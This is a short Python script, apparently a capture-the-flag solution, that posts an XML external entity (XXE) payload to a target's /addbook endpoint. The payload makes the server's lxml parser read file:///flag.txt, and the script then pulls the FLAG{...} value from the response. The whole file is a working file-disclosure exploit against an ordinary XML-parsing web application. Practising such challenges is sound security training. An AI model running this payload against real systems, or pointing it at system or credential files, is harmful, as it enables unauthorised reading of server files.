import sys, re, html, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# /addbook parses the xml form field with lxml resolve_entities=True: external entity reads /flag.txt
xml = '<?xml version="1.0"?><!DOCTYPE b [<!ENTITY x SYSTEM "file:///flag.txt">]><Book><ISBN>&x;</ISBN></Book>'
body = urllib.request.urlopen(base + '/addbook', urllib.parse.urlencode({'xml': xml}).encode()).read().decode()
m = re.search(r'FLAG\{[^}]+\}', html.unescape(body))
if not m: print(body[-600:]); sys.exit(1)
print(m.group(0))
